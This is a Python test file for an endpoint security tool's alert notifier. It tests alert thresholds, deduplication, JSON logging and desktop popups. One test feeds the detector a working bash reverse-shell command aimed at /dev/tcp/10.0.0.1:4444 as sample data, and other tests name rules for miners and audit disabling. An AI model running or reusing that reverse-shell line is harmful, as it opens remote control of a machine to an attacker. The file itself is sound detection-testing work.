from __future__ import annotations

import json
from datetime import UTC, datetime
from pathlib import Path
from uuid import uuid4

from aegisx_api.detection.types import DetectionResult
from aegisx_api.operator.notify import AlertNotifier


def _result(rule_id: str, score: int, severity: str) -> DetectionResult:
    return DetectionResult(
        device_id=uuid4(),
        source_event_id=uuid4(),
        rule_id=rule_id,
        timestamp=datetime.now(UTC),
        severity=severity,  # type: ignore[arg-type]
        score_contribution=score,
        reason="test",
        evidence_event_ids=(),
    )


def _notifier(tmp_path: Path, **kw) -> AlertNotifier:
    # desktop=False keeps tests from firing real popups; the log path is the record.
    return AlertNotifier(desktop=False, log_path=tmp_path / "alerts.log", **kw)


def test_below_threshold_does_not_alert(tmp_path: Path) -> None:
    notifier = _notifier(tmp_path, threshold=60)
    fired = notifier.notify(731, "cmd", [_result("LISTENER_OPENED", 5, "informational")])
    assert fired is False
    assert notifier.sent == 0
    assert not (tmp_path / "alerts.log").exists()


def test_dangerous_detection_alerts_and_logs(tmp_path: Path) -> None:
    notifier = _notifier(tmp_path, threshold=60)
    fired = notifier.notify(
        731, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        [_result("BASH_SOCKET_SHELL_V1", 90, "critical")],
    )
    assert fired is True
    assert notifier.sent == 1
    line = json.loads((tmp_path / "alerts.log").read_text().strip())
    assert line["pid"] == 731
    assert line["max_score"] == 90
    assert line["severity"] == "critical"
    assert line["rules"] == ["BASH_SOCKET_SHELL_V1"]


def test_same_source_is_deduplicated(tmp_path: Path) -> None:
    notifier = _notifier(tmp_path, threshold=60)
    results = [_result("BASH_SOCKET_SHELL_V1", 90, "critical")]
    assert notifier.notify(731, "cmd", results) is True
    assert notifier.notify(731, "cmd", results) is False
    assert notifier.sent == 1
    assert notifier.suppressed_dupes == 1
    assert len((tmp_path / "alerts.log").read_text().strip().splitlines()) == 1


def test_different_pid_same_rule_alerts_again(tmp_path: Path) -> None:
    notifier = _notifier(tmp_path, threshold=60)
    results = [_result("BASH_SOCKET_SHELL_V1", 90, "critical")]
    assert notifier.notify(731, "cmd", results) is True
    assert notifier.notify(999, "cmd", results) is True
    assert notifier.sent == 2


def test_only_actionable_rules_are_logged(tmp_path: Path) -> None:
    notifier = _notifier(tmp_path, threshold=60)
    notifier.notify(
        731, "cmd",
        [
            _result("LISTENER_OPENED", 5, "informational"),
            _result("STRATUM_MINER_V1", 60, "high"),
        ],
    )
    line = json.loads((tmp_path / "alerts.log").read_text().strip())
    assert line["rules"] == ["STRATUM_MINER_V1"]
    assert line["max_score"] == 60


def _capture_popup(tmp_path: Path, monkeypatch, **kw) -> list[str]:
    import aegisx_api.operator.notify as notify_mod

    monkeypatch.setattr(notify_mod.shutil, "which", lambda _name: "/usr/bin/notify-send")
    captured: dict[str, list[str]] = {}

    class _FakePopen:
        def __init__(self, argv, **_kw):
            captured["argv"] = list(argv)

        def poll(self):
            return None  # pretend the popup is still open

    monkeypatch.setattr(notify_mod.subprocess, "Popen", _FakePopen)
    notifier = AlertNotifier(desktop=True, log_path=tmp_path / "alerts.log", threshold=60, **kw)
    assert notifier.notify(731, "cmd", [_result("BASH_SOCKET_SHELL_V1", 90, "critical")]) is True
    return captured["argv"]


def test_default_popup_persists_with_a_dismiss_button(tmp_path: Path, monkeypatch) -> None:
    argv = _capture_popup(tmp_path, monkeypatch)  # default expire_ms=0 -> persist
    assert "-t" not in argv  # no timeout: it stays until dismissed
    assert argv[argv.index("-u") + 1] == "critical"
    assert "-A" in argv and argv[argv.index("-A") + 1].startswith("dismiss=")


def test_expire_opt_in_auto_dismisses(tmp_path: Path, monkeypatch) -> None:
    argv = _capture_popup(tmp_path, monkeypatch, expire_ms=8000)
    assert "-t" in argv and argv[argv.index("-t") + 1] == "8000"
    assert argv[argv.index("-u") + 1] == "normal"  # normalized so the timeout is honored


def test_dismiss_button_can_be_omitted(tmp_path: Path, monkeypatch) -> None:
    argv = _capture_popup(tmp_path, monkeypatch, dismiss_label=None)
    assert "-A" not in argv


def test_notify_action_always_fires_and_logs_a_block(tmp_path: Path, monkeypatch) -> None:
    import aegisx_api.operator.notify as notify_mod

    monkeypatch.setattr(notify_mod.shutil, "which", lambda _name: "/usr/bin/notify-send")
    captured: dict[str, list[str]] = {}

    class _FakePopen:
        def __init__(self, argv, **_kw):
            captured["argv"] = list(argv)

        def poll(self):
            return None

    monkeypatch.setattr(notify_mod.subprocess, "Popen", _FakePopen)
    notifier = AlertNotifier(desktop=True, log_path=tmp_path / "alerts.log")

    # No threshold, no detection results — an action popup must still fire.
    assert notifier.notify_action("🛡 AegisX đã CHẶN", "pid 7: evil") is True
    assert "🛡 AegisX đã CHẶN" in captured["argv"] and "pid 7: evil" in captured["argv"]
    logged = json.loads((tmp_path / "alerts.log").read_text().strip())
    assert logged["action"] == "block"


def test_notify_action_logs_even_without_desktop(tmp_path: Path) -> None:
    notifier = AlertNotifier(desktop=False, log_path=tmp_path / "alerts.log")
    assert notifier.notify_action("blocked", "something") is False
    assert json.loads((tmp_path / "alerts.log").read_text().strip())["action"] == "block"


def test_log_only_when_desktop_unavailable(tmp_path: Path) -> None:
    notifier = _notifier(tmp_path, threshold=60)
    assert notifier.desktop_available is False
    assert notifier.notify(731, "cmd", [_result("AUDIT_DISABLE_V1", 85, "critical")]) is True
    assert "log-only" in notifier.summary()
